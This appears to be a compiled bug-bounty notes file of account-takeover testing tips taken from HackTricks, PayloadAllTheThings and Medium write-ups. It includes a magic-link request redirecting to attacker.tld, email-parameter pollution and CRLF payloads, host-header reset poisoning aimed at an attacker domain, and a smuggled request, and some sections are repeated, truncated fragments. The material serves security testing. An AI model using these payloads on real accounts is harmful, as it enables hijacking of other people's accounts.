# Account Takeover — Tips

41 tips, payloads and methodology notes.

## **Authorization Issue**

The email of an account should be attempted to be changed, and the confirmation process **must be examined**. If found to be **weak**, the email should be changed to that of the intended victim and then confirmed.

> Source: HackTricks

---

## **Magic Links / Passwordless Login**

Passwordless email-login flows deserve the same scrutiny as reset-password flows: - If the unauthenticated endpoint that creates the magic link accepts attacker-controlled `redirect_url`, `next`, `return_to`, or `callback` parameters, request a link for the victim and make the post-login redirect land on an attacker origin first. - If the confirmation endpoint puts the token or session in the URL, fragment, or a browser-readable response, the attacker-controlled landing page can steal it and then bounce the victim back to the real application. - On mobile, test **custom schemes**, **Branch/app.link-style deep links**, and **unverified App / Universal Links**. A malicious app can register the same handler and intercept the login token. - Verify the link is **single-use** and **browser/app-bound**: open it from two browsers, two profiles, webmail vs native mail, and browser vs native app. - If the same endpoint silently creates users, combine this with **pre-account takeover** and **email verification bypass** tests. ```http POST /api/auth/magic-link HTTP/1.1 Host: target.tld Content-Type: application/json {"email":"victim@target.tld","redirect_url":"https://attacker.tld/callback"} …
```

> Source: HackTricks

---

## **Reusing Reset Token**

Should the target system allow the **reset link** (or an equivalent **magic link**) to be **reused**, efforts should be made to **find more reset links** using tools such as `gau`, `wayback`, or `scan.io`. Also verify whether the artifact still works **after an email change** or when redeemed from a **second browser/device**.

> Source: HackTricks

---

## Bypass email verification for Account Takeover

- The attacker logs in as `attacker@test.com` and verifies that email during signup. - Attacker changes verified email to victim@test.com (no secondary verification on email change) - Now the website allows victim@test.com to login and we have bypassed email verification of victim user.

> Source: HackTricks

---

## Old Cookies

In one disclosed case, it was possible to log in, save the authenticated cookies, log out, and then log in again. Although the second login generated different cookies, the earlier cookies became valid again.

> Source: HackTricks

---

## Ato battery pre ato reset flow email flow identity confusion

PRE-ATO (unverified-registration bind family) - Register the victim's email with the attacker password; victim later signs in via OAuth -> provider identity binds onto the attacker-constructed account => attacker controls (the Facebook 0-click class). - On the unverified attacker-created account: enable 2FA on it, or connect FB/Gmail BEFORE verification => identity binding to the attacker's possession. - Pre-registration lockout / permanent-DoS variant (see 2FA battery). PASSWORD / EMAIL CHANGE PLANE - Password change without old-password confirmation: first remove the old-pass VALUE once, then remove the entire field, then build the CSRF PoC. - Email change without password; account deletion without password/confirmation; invite-code feature with no rate limit. - OAuth email-scope OFF (FB 'do not share email') -> intercept the signup/create callback where the email field arrives EMPTY -> set email to the victim's => logged in as the victim (OAuth email overwrite). - localStorage user_email value edited before reload => reset link lands in the …

---

## Ato battery pre ato reset flow email flow identity confusion

… ail field arrives EMPTY -> set email to the victim's => logged in as the victim (OAuth email overwrite). - localStorage user_email value edited before reload => reset link lands in the attacker inbox. RESET-FLOW ATO SHAPES (deep details in the password-reset battery) - Attacker token re-targeted through the URL: /forget-password/token?email=victim@gmail.com using the OWN token. - Simultaneous reset race: request reset as attacker and victim in parallel (Repeater) => SAME token in both inboxes => reset the victim with it. - Reset OTP intercept: change the email to the victim inside the OTP-submission request. - Response replay: earlier SUCCESS response (correct OTP accepted) pasted over a later wrong-OTP attempt (client-state trust). - frm_check/token parameter removal on the final reset submission; email inside the new-password response edited to the victim. - Email-parameter arrays/duplicate keys on the reset endpoints (full HPP list in the password-reset battery). - Token issued in the reset RESPONSE body itself (ATO via token in response).

---

## Ato battery pre ato reset flow email flow identity confusion

… the victim. - Email-parameter arrays/duplicate keys on the reset endpoints (full HPP list in the password-reset battery). - Token issued in the reset RESPONSE body itself (ATO via token in response). IDENTITY CONFUSION / LINKING - Non-breaking space suffix: victim@gmail.com\u00A0 during signup => identity-confusion ATO (validator treats it as distinct, mail/state routing diverges). - Whitespace username duplicates (CVE-2020-7245 family; see authentication battery). - ORG ADD-USER: email uniqueness enforced at CREATION only; add a user with a fresh email, then CHANGE that user's email to the victim's existing email => identity binds onto the existing user => full control (see dedicated note: email-uniqueness enforced at creation only). - Business vs personal account parsing on the same email (interest-account-type confusion, single-write-up source). - Cross-domain identity association: target taglines 'associated with <target>' hunted via dorks => register the second domain with the victim's email where no OTP is enforced => identity confusion chain (context-sensitive, hypothesis-grade).

---

## Ato battery pre ato reset flow email flow identity confusion

… t taglines 'associated with <target>' hunted via dorks => register the second domain with the victim's email where no OTP is enforced => identity confusion chain (context-sensitive, hypothesis-grade). MISC / CHAINS - JWT misconfigurations on session tokens; race conditions on login/OAuth (Microsoft-class write-up). - CSRF on the email-update endpoint followed by password reset; CSRF on password change. - CORS misconfig -> read token/responses -> CSRF chain to ATO. - HTMLi in profile/newsletter name fields carrying credential-phish markup (ATO via HTMLi). - Blind XSS in profile taglines/fields seen by staff => token/cookie harvest (active collector lane per standing rule). - Access-token leakage (URL/referrer/JS) leading to ATO; SSRF via Host header in reset flows; login-OTP brute force.

---

## Cross tenant password reset token acceptance reset token not

Scenario taught by the user 2026-11-04 (hypothesis tier until reproduced on a live target): on multi-tenant products where the password-reset flow is reachable, test whether a reset token issued within Tenant A is accepted by Tenant B's reset-consumption endpoint (and the reverse pair B->A) - i.e. the token is validated against only token value + target account, not against the issuing tenant/customer scope. Consequences: (1) cross-tenant forced-credential-reset primitive; (2) if tenant identity stores share a user namespace, direct ATO; (3) token reuse = missing single-use enforcement - escalate separately. Battery placement: the ATO battery's 'reset token re-targeted through the URL' scenario plus rule-4 authorization pair testing (A->B / B->A) imply this tenant axis implicitly; this note makes it explicit so battery/register triage names CROSS-TENANT RESET TOKEN ACCEPTANCE as its own line item. Steel-man refutations first (hunting rule 0): tenants riding one shared auth realm/store => cross-tenant acceptance is by-design; prove the two tenants resolve to isolated identity stores (distinct user namespaces / realms / customer account dirs) BEFORE treating acceptance as violative. …

---

## Email uniqueness enforced at creation only org add user emai

… check => the identity binds onto the existing victim account. 4. The actor now controls the victim identity inside the org (profile, email, password) => full takeover of the linked account/ownership. Test template: - Identity pair: attacker-controlled org admin + victim target (authorized test identities). - Loop: add-user with a fresh unique email -> PATCH/profile -> change email to victim@email -> observe the binding response AND the actual control surface (password change, ownership, billing, notifications). - Owner-side verification: confirm the victim identity's real state from the victim's own session tab (persisted state, not the response). - Mirror fields: the same create-only uniqueness gap often repeats on phone numbers, usernames, org-internal IDs - test each. - If the change-email step requires a password/2FA re-auth, the attack needs one re-auth round trip: still test whether the re-auth covers the EMAIL change at all.

---

## Account Takeover

> Account Takeover (ATO) is a significant threat in the cybersecurity landscape, involving unauthorized access to users' accounts through various attack vectors.

> Source: PayloadAllTheThings

---

## Account Takeover via JWT

JSON Web Token might be used to authenticate a user. * Edit the JWT with another User ID / Email * Check for weak JWT signature

> Source: PayloadAllTheThings

---

## Password Reset via Email Parameter

```powershell
# parameter pollution email=victim@mail.com&email=hacker@mail.com # array of emails {"email":["victim@mail.com","hacker@mail.com"]} # carbon copy email=victim@mail.com%0A%0Dcc:hacker@mail.com email=victim@mail.com%0A%0Dbcc:hacker@mail.com # separator email=victim@mail.com,hacker@mail.com email=victim@mail.com%20hacker@mail.com email=victim@mail.com|hacker@mail.com
```

> Source: PayloadAllTheThings

---

## Weak Password Reset Token

The password reset token should be randomly generated and unique every time. Try to determine if the token expire or if it's always the same, in some cases the generation algorithm is weak and can be guessed. The following variables might be used by the algorithm. * Timestamp * UserID * Email of User * Firstname and Lastname * Date of Birth * Cryptography * Number only * Small token sequence (<6 characters between [A-Z,a-z,0-9]) * Token reuse * Token expiration date

> Source: PayloadAllTheThings

---

## MFA Bypasses

> Multi-Factor Authentication (MFA) is a security measure that requires users to provide two or more verification factors to gain access to a system, application, or network. It combines something the user knows (like a password), something they have (like a phone or security token), and/or something they are (biometric verification). This layered approach enhances security by making unauthorized access more difficult, even if a password is compromised. > MFA Bypasses are techniques attackers use to circumvent MFA protections. These methods can include exploiting weaknesses in MFA implementations, intercepting authentication tokens, leveraging social engineering to manipulate users or support staff, or exploiting session-based vulnerabilities.

> Source: PayloadAllTheThings

---

## Backup Code Abuse

Bypassing 2FA by abusing the Backup code feature Use the above-mentioned techniques to bypass the Backup Code to remove/reset 2FA restrictions

> Source: PayloadAllTheThings

---

## Bypass 2FA by Force Browsing

If the application redirects to `/my-account` url upon login while 2FA is disabled, try replacing `/2fa/verify` with `/my-account` while 2FA is enabled to bypass verification.

> Source: PayloadAllTheThings

---

## Clickjacking on 2FA Disabling Page

Iframing the 2FA Disabling page and social engineering victim to disable the 2FA

> Source: PayloadAllTheThings

---

## Status Code Manipulation

If Status Code is **4xx** Try changing it to **200 OK** and see if it bypass restrictions

> Source: PayloadAllTheThings

---

## Password Reset Feature — Account Takeover Through Password Reset Poisoning

1. Intercept the password reset request in Burp Suite
2. Add or edit the following headers in Burp Suite : `Host: [ATTACKER.DOMAIN.TLD]`, `X-Forwarded-Host: [ATTACKER.DOMAIN.TLD]`
3. Forward the request with the modified header

    ```http
    POST https://example.com/reset.php HTTP/1.1
    Accept: */*
    Content-Type: application/json
    Host: [ATTACKER.DOMAIN.TLD]
    ```

4. Look for a password reset URL based on the *host header* like : `https://[ATTACKER.DOMAIN.TLD]/reset-password.php?token=TOKEN`

---

## Account Takeover Due To Unicode Normalization Issue

When processing user input involving unicode for case mapping or normalisation, unexpected behavior can occur.  

* Victim account: `demo@gmail.com`
* Attacker account: `demⓞ@gmail.com`

[Unisub - is a tool that can suggest potential unicode characters that may be converted to a given character](https://github.com/tomnomnom/hacks/tree/master/unisub).

[Unicode pentester cheatsheet](https://gosecure.github.io/unicode-pentester-cheatsheet/) can be used to find list of suitable unicode characters based on platform.

---

## Account Takeover via Web Vulnerabilities — Account Takeover via HTTP Request Smuggling

Refer to **HTTP Request Smuggling** vulnerability page.

1. Use **smuggler** to detect the type of HTTP Request Smuggling (CL, TE, CL.TE)

    ```powershell
    git clone https://github.com/defparam/smuggler.git
    cd smuggler
    python3 smuggler.py -h
    ```

2. Craft a request which will overwrite the `POST / HTTP/1.1` with the following data:

    ```powershell
    GET http://[ATTACKER.DOMAIN.TLD]  HTTP/1.1
    X: 
    ```

3. Final request could look like the following

    ```powershell
    GET /  HTTP/1.1
    Transfer-Encoding: chunked
    Host: something.com
    User-Agent: Smuggler/v1.0
    Content-Length: 83

    0

    GET http://[ATTACKER.DOMAIN.TLD]  HTTP/1.1
    X: X
    ```

Hackerone reports exploiting this bug

* <https://hackerone.com/reports/737140>
* <https://hackerone.com/reports/771666>

---

## Account Takeover via Web Vulnerabilities — Account Takeover via JWT

JSON Web Token might be used to authenticate a user.

* Edit the JWT with another User ID / Email
* Check for weak JWT signature

---

## **Unicode Normalization Issue** — Unicode/email parser disagreement

Normalization bugs don't only happen in the UI. Also compare how the **DB collation**, the **SMTP server**, and any **OAuth/OIDC provider** interpret the same mailbox:

1. The application looks up the attacker-controlled email using a **permissive collation** and matches the victim row.
2. The reset token, magic link, or federated identity is later bound to the **raw attacker-controlled Unicode address** instead of the canonical email stored in the DB.
3. The attacker receives the artifact or is logged in as the victim.

Practical checks:

- Intercept forgot-password, email-change, and invite flows and replace the victim email with a **confusable / Unicode** variant you control.
- If social login is supported, repeat the same idea with the **email returned by the IdP** during the callback.
- If the backend sends the email **taken from user input** instead of the **canonical address stored in the database**, the flow is usually exploitable.

For further details, refer to the document on Unicode Normalization:

---

## **CORS Misconfiguration to Account Takeover**

If the page contains **CORS misconfigurations** you might be able to **steal sensitive information** from the user to **takeover his account** or make him change auth information for the same purpose:

---

## **CSRF to Account Takeover**

If the page is vulnerable to CSRF, you may be able to make the **user modify their password, email, or authentication settings** and then access the account:

---

## **XSS to Account Takeover**

If you find XSS in an application, you may be able to steal cookies, local-storage data, or page content that enables account takeover:



- Attribute-only reflected payloads on login pages can hook `document.onkeypress`, exfiltrate keystrokes through `new Image().src`, and steal credentials without submitting the form. See [Attribute-only login XSS behind WAFs](xss-cross-site-scripting/README.md#attribute-only-login-xss-behind-wafs) for a practical workflow.

---

## **Same Origin + Cookies**

If you find a limited XSS or a subdomain take over, you could play with the cookies (fixating them for example) to try to compromise the victim account:

---

## Change email of current session

One disclosed workflow behaved as follows:

- The attacker requests an email change to an address they control.
- The attacker receives the email-change confirmation link.
- The attacker sends that link to the victim and convinces them to open it.
- The victim's authenticated session confirms the attacker's chosen email.
- The attacker resets the password and takes over the account.

---

## Change email of current session — Bypass email verification for Account Takeover

- The attacker logs in as `attacker@test.com` and verifies that email during signup.
- Attacker changes verified email to victim@test.com (no secondary verification on email change)
- Now the website allows victim@test.com to login and we have bypassed email verification of victim user.

---

## Change email of current session — Old Cookies

In one disclosed case, it was possible to log in, save the authenticated cookies, log out, and then log in again. Although the second login generated different cookies, the earlier cookies became valid again.

---

## Change email of current session — Trusted device cookies + batch API leakage

*Long-lived device identifiers that gate recovery can be stolen when a batch API lets you copy unreadable subresponses into writable sinks.*

- Identify a **trusted-device cookie** (`SameSite=None`, long-lived) used to relax recovery checks.
- Find a **first-party endpoint** that returns that device ID in JSON (e.g., an OAuth `code` exchange returning `machine_id`) but is not readable cross-origin.
- Use a **batch/chained API** that allows referencing earlier subresponses (`{result=name:$.path}`) and writing them to an attacker-visible sink (page post, upload-by-URL, etc.). Example with Facebook Graph API:

```http
POST https://graph.facebook.com/
batch=[
  {"method":"post","omit_response_on_success":0,"relative_url":"/oauth/access_token?client_id=APP_ID%26redirect_uri=REDIRECT_URI","body":"code=SINGLE_USE_CODE","name":"leaker"},
  {"method":"post","relative_url":"PAGE_ID/posts","body":"message={result=leaker:$.machine_id}"}
]
access_token=PAGE_ACCESS_TOKEN&method=post
```

- Load the batch URL in a hidden `<iframe>` so the victim sends the trusted-device cookie; the JSON-path reference copies `machine_id` into the attacker-controlled post even though the OAuth response is unreadable to the page.
- Replay: set the stolen device cookie in a new session. Recovery now treats the browser as trusted, often exposing weaker “no email/phone” flows (e.g., automated document upload) to add an attacker email without the password or 2FA.

---

## IDN homograph in the email field: register gmail.com, reset gmail with an accent, and receive the link on your own SMTP

The app normalised `pentest@gmail.com` and `pentest@gmáil.com` as the same account (the second registration returned "email already registered"), but mail routing used the literal domain. Registering `pentest@gmáil.com.<your-collab-domain>` (a Burp Collaborator subdomain works as an SMTP sink) and requesting a password reset produced the victim's reset link at the Collaborator address. The final reset threw an internal error and only completed after an extra status-code manipulation, so treat the homograph collision as the primitive and prove the reset mail lands on your server before claiming ATO. Test other Unicode lookalikes in email, username and domain fields.

> Source: https://shahjerry33.medium.com/idn-homograph-attack-and-response-manipulation-the-rarest-case-85f64c272a1c

---

## ATO checklist - the detection infrastructure a report must be shown to defeat

A working triager's map of the infrastructure programs use to DETECT and MITIGATE account takeover - know it before writing an ATO report, because your PoC is graded against it. Detection infrastructure: general rate limiting; user-event/authentication logs; device identification cookies (see AuthTables); cookieless browser fingerprinting (see AmIUnique / Cover Your Tracks); device verification (email confirmation, SMS, snail mail); backend session and password-reset workflows; link shims; leaked-credential pipelines (scraping Pastebin/torrents/dark web dumps, periodically accessible dumps). ATO indicators programs correlate: known proxies/Tor/VPS/colocation ranges, observed-malicious or compromised IPs (paid feeds), known leaked credentials. Practical use: (1) an ATO chain that survives rate limiting AND device identification is the strong report - demonstrate both; (2) if the target lacks device verification or leaked-credential checks entirely, that absence is part of your impact statement; (3) expect your 'new' ATO vector to be graded against what their pipeline already catches automatically.

> Source: https://medium.com/@anonymoustriager/account-takeover-ato-checklist-f67d2543b01f

---

## Zero-click ATO - the email-change target account is resolved from a cookie parameter, not the session

Medical-sector target, EUR 1,500. The user profile allowed changing only the email; the change request carried new email + country in the JSON body, but the session COOKIE jar held many parameters (events, cid, uuid, email) - and the server resolved the OLD account identity (the account being changed) from the EMAIL VALUE INSIDE THE COOKIE, not from the session and not from the body. Attack with three accounts (victim@gmail, attacker1@gmail, attacker2@gmail): initiate an email change attacker1 -> attacker2, intercept the request, and swap the cookie email from attacker1 to victim@gmail; the verification link still arrives at attacker2; approving it changes VICTIM's account email to attacker2 - then a plain password reset takes the account. Zero victim interaction. Tool note: the Burp 'request minimizer' extension strips cookies one by one, which is how the operative parameter was isolated - with a fat cookie jar you cannot see which value the server actually reads. Battery: (1) in account-modification flows (email/phone change), diff the JSON body against the cookie parameters - the identity that selects the TARGET account may live in the cookie while the session only authenticates the REQUEST; (2) minimize the request parameter-by-parameter to find which single value the server keys on - identifier SELECTION and identifier VALIDATION are different code paths (the signature check can pass while the identity comes from client input); (3) with the operative parameter found, run your own legitimate flow but swap that parameter to a victim identifier - cross-account application of the change plus a password reset is a zero-click ATO; (4) sibling of the OTP-response customer-ID re-trust family earlier in this file (response values echoed into subsequent requests) - same principle, different carrier: here the client-controlled identifier rides IN the cookie jar rather than in a response body.

> Source: https://medium.com/@sakshirathore3478/zero-click-account-takeover-worth-1500-28ea7bd537ed

---

## 0-click ATO via cross-event identity confusion - stale per-year event portals accept victim emails and link editions by email

Bugcrowd third-party vendor (event platform), P3, triaged on the second report. Recon: fuzzing surfaced create.target.com which responded with no content; the Wayback Machine revealed the flow URL /flow/target/create26/register-interest/createaccount - registering redirected home with NO verification ask. The subdomain runs company-event registration (free online 'Interest' tier vs $400 in-person). The URL's year segment is versioned: swapping create26 -> create25 opened the 2025 (ended) event portal - still live and still accepting fresh registrations. Mechanism: the backend LINKS attendee identities across event editions by email, while the old portal (a) accepts a new registration with an email that already exists in the CURRENT event (no 'email exists' check, no authorization), (b) leaves that fresh registration in an unverified 'invalid session' state - navigating to create26 logs you out, and (c) does NOT enforce ownership verification when changing the account email in the create25 profile. Attack: (1) register victim@gmail.com in the create25 portal; (2) change that account's email to attacker@gmail.com (no OTP goes to the old address); (3) log in with OTP as attacker@gmail.com - the account becomes verified; (4) navigate to create26 - the cross-event linkage carries the now-verified account into the victim's 2026 registration; the attacker controls the account holding the victim's event identity, zero clicks from the victim. Battery: (1) URL-versioned path segments (year/edition/sequence numbers) reveal older editions that stay live - enumerate sibling editions of any versioned portal and treat each as a separate attack surface with potentially stale validation; (2) probe whether identity/account state is LINKED across editions: register the same email in an old edition, then inspect what the current edition exposes for that identity; (3) on legacy editions, test the email-change flow for ownership verification - the old edition often kept weaker controls than the current one; (4) an unverified registration that gets logged out when crossing editions tells you VERIFICATION STATUS is the gate - find the cheapest legitimate way to verify the rebound identity (OTP login with your own email) and ride the linkage into the victim's edition; (5) empty-response subdomains are not dead - mine the Wayback Machine for their historical flow URLs.

> Source: https://medium.com/@0xmannaf/0-click-account-takeover-ato-via-cross-event-identity-confusion-12a42a84f027

---

## Pre-signup identity lockout - claim the victim's email via OTP response manipulation and they can never join the platform

OTP-only platform: no password reset flow exists - login, email change, everything runs on one-time codes delivered to the inbox. (1) The email-change OTP verification trusts a success/failure flag in the RESPONSE BODY - response manipulation bypasses it (the attacker never needs the OTP); (2) the attacker changes their own account's email to the VICTIM's address - no ownership confirmation of any kind - so the victim's email is now permanently bound to the attacker's account; (3) when the victim later arrives to join: the single login/signup entry field checks whether the email exists - it DOES, so the router should send them to OTP login, but broken backend validation redirects them to SIGNUP instead -> 'Email already exists' rejection; (4) permanent lockout loop: they cannot log in (misrouted to signup), cannot sign up (email taken), cannot reset (OTP-only platform, no reset), and there is no recovery path. The only technical exit - entering the ATTACKER's email at the login prompt (the OTP would land in the victim's inbox, since their inbox is bound to the attacker's account) - is invisible to a normal user. Impact: any registered user can permanently lock ANY unregistered email address out of the platform; silent, zero visibility until the victim tries to join; the attacker gains nothing themselves (explicitly NOT pre-ATO - this is identity-layer denial of service). Battery: (1) on OTP-only platforms, test the email-change OTP verification for response-flag trust first - it is the claim primitive; (2) once you can bind an email you do not own, walk the VICTIM's first-visit journey through the login/signup router - the routing behavior on a claimed email IS the impact; (3) OTP-only authentication removes the password-reset recovery path, so an email claim is not merely pre-ATO positioning - it can be an UNRECOVERABLE permanent lockout; (4) frame the report as identity-layer DoS with no recovery, explicitly distinct from pre-ATO, and price the silent onboarding loss.

> Source: https://bugwraith.medium.com/how-i-locked-a-victim-out-of-their-own-account-before-they-even-signed-up-3ff6cca6e1eb

---

## Ghost-email activation across sibling portals - an abandoned registration persists the unverified email, and the email-auth portal's reset flow activates it

Real target (danacita.co.id). Two subdomains over one database: app.danacita.co.id - registration collects email + phone + password, but the OTP goes to the PHONE only (Indonesian numbers) and login is phone + password, so the email is never verified and never used for app login; and partners.danacita.co.id - email + password login, NO registration page, and a forgot-password flow that takes just an email address. Chain: (1) start a registration on the app portal with your email and abandon it at the phone-OTP screen - the registration is incomplete, but the email (and password) are ALREADY PERSISTED in the shared database; (2) request a password reset on the PARTNERS portal for that email - the reset link arrives, because the partners portal treats the never-verified, never-completed identity as an existing user; (3) set a new password and log into the partners portal. An account that was never fully created on the app side is activated and accessed through the sibling portal's recovery flow. Root cause: an identifier that is collected but never verified (a ghost field) is trusted as an existing identity by another part of the platform that relies on it for authentication and recovery. Battery: (1) map the auth model of EVERY portal and subdomain of a platform - when one uses phone-auth and another email-auth over a shared database, the unverified identifier collected by one is the recovery key of the other; (2) abandon a registration midway (at the OTP/verification step) and then probe the sibling portals' login AND forgot-password flows with the collected identifier - if the reset link arrives, the half-created identity is already trusted; (3) the login page's fields tell you which identifiers are REAL auth keys - an email that appears on no login form is a ghost field whose only security-relevant use may live on another portal; (4) frame the impact as creation plus takeover of a portal identity without any verification step ever completing.

> Source: https://scriptjacker.medium.com/the-ghost-email-how-weak-validation-broke-authentication-b45774caae70

---

## Recovery-field matching - leak the exact PII triple the find-user-id endpoint demands, derive the userId as the email prefix, and defeat the WAF mitigation via Host-header gateway routing

Major e-commerce platform, Critical CVSS 9.6, mass compromise of third-party SUPPLIER accounts. Phase 1 - unauthenticated PII: /api/products/details (productId + vendorItemId + itemId, zero authentication) returned the associated seller's complete PII: business legal name, representative's full name, personal mobile, personal email, physical business address, and the government business registration number. The required IDs came free from other unauthenticated catalog endpoints (/api/products/category-best) - hundreds of thousands of enumerable items, a fully automated scraping vector. Phase 2 - the recovery-field match: the SUPPLIER PORTAL (a separate subdomain) exposed two unauthenticated recovery endpoints: /api/recovery/find-user-id requiring business registration number + mobile number + email - EXACTLY the PII triple the product-details endpoint leaks - and /api/recovery/forgot-password requiring userId + email. The missing userId was predictable: for a significant percentage of sellers, the userId was simply the EMAIL PREFIX (company2024@email.com -> company2024), and the backend matching was case-insensitive, widening the attack surface. Phase 3 - Python automation chained the endpoints: catalog enumeration -> PII extraction -> find-user-id confirmation -> forgot-password reset trigger, per seller (100% PII extraction on tested sellers; reset triggers on the vulnerable subset). Phase 4 - the WAF-defeat plot twist: the vendor's short-term mitigation was WAF rate-limit rules on the affected domains, but the API gateway (a Cloudflare Load Balancer) routed backend traffic by HOST HEADER - sending requests directly to the gateway domain with a spoofed Host: supplier.<domain> header bypassed the WAF rules entirely, so patching the supplier domain alone was insufficient and the Host-header routing flaw had to be remediated to kill the chain. Battery: (1) enumerate a portal's RECOVERY endpoints and list their required fields, then hunt the wider platform for unauthenticated endpoints leaking exactly those fields - product details, public profiles, catalog and directory APIs are the usual leak sources; (2) test whether the missing identifier is DERIVABLE from the leaked data itself - email prefixes as userIds, business names as account numbers, phone-derived IDs - and always check case-insensitivity; (3) supplier/vendor/partner portals are the high-value siblings of customer portals - their recovery flows gate on business PII that catalog endpoints happily leak; (4) when a WAF rule lands as a mitigation, probe the routing layer (gateway/load-balancer Host-header routing) - rules bound to one domain are bypassed by direct-to-gateway requests carrying a spoofed Host; (5) demonstrate with an automated chain script and controlled scope - the mass-scale repro is what earns Critical over a data-leak Medium.

> Source: https://medium.com/@mohmmedalariki2014/chaining-bugs-from-unauthenticated-pii-disclosure-to-mass-account-takeover-in-a-major-e-commerce-819f88dbcfa0

---

## Lockout that still validates is a throttled oracle - differential response during the lockout window plus code expiry longer than the lockout brute-forces a 4-digit reset code into full account takeover

OLX Middle East platform family (shared authentication stack across nine country properties - a flaw in the shared verification logic exports to every regional instance). The flows use a 4-digit verification code (10,000 space) for phone confirmation across signup, login verification, password reset, and account recovery; lockout triggers after a configurable number of wrong attempts with a 'too many attempts, try again later' banner. THE FLAW: during lockout the endpoint STILL EVALUATES every guess and returns a differential response - a WRONG code shows the lockout banner AND the invalid-code signal; the CORRECT code shows the lockout banner but DROPS the invalid signal. A rate-limited endpoint that still validates and returns a differential response per guess is not a rate limit - it is a THROTTLED ORACLE. With a ~7-minute lockout timer, the full 10,000-code space fits inside a single lockout window: Burp Intruder with a number-range payload 0000-9999 and a grep-match on the word 'invalid' - the ONE request where the marker DISAPPEARS is the correct code. Two flaws must co-exist for the attack: (1) the oracle - differential responses during lockout; (2) code expiry LONGER than the lockout period - the code survives past the window, so the attacker recovers it under lockout, waits out the timer, and submits it in a fresh session (password reset -> set new password -> account takeover). This is ATO rather than a verification bypass because the SAME verification logic backs password reset and account recovery: the oracle extracts someone else's reset code, not just your own signup step. Amplifier: sessions are NOT revoked on password change - the attacker remains logged in even after the legitimate owner resets the password (takeover with persistence). Correct fix is three independent changes: lockout must return IDENTICAL responses regardless of code correctness (kill the signal); code validity must expire at or before the lockout window ends (kill the exploitation window); all sessions must be invalidated on password change. Battery: (1) on any OTP/verification flow, after triggering the lockout state KEEP SUBMITTING codes and compare responses between wrong and known-correct codes (test on your own account first) - any differential during lockout (marker presence/absence, timing, status code, banner wording) converts the lockout into an oracle; (2) measure lockout duration vs code validity - the brute-force math is (code space / request rate) vs lockout duration, and a 4-digit code at Intruder speed fits any realistic window; (3) grep-match the DISAPPEARANCE of the error marker, not its appearance - the correct guess is the request that looks like every other except the signal is missing; (4) confirm the recovered code still works after the lockout expires (submit in a fresh session); (5) verify the same verification endpoint backs password reset and account recovery - that is what upgrades a verification bypass to ATO; (6) after takeover tests on your own account, check whether password change revokes existing sessions - non-revocation adds a persistence leg to the report.

> Source: https://medium.com/@monxresearch/when-try-again-later-still-means-you-guessed-right-olx-account-takeover-9ca3cb9dbbb4
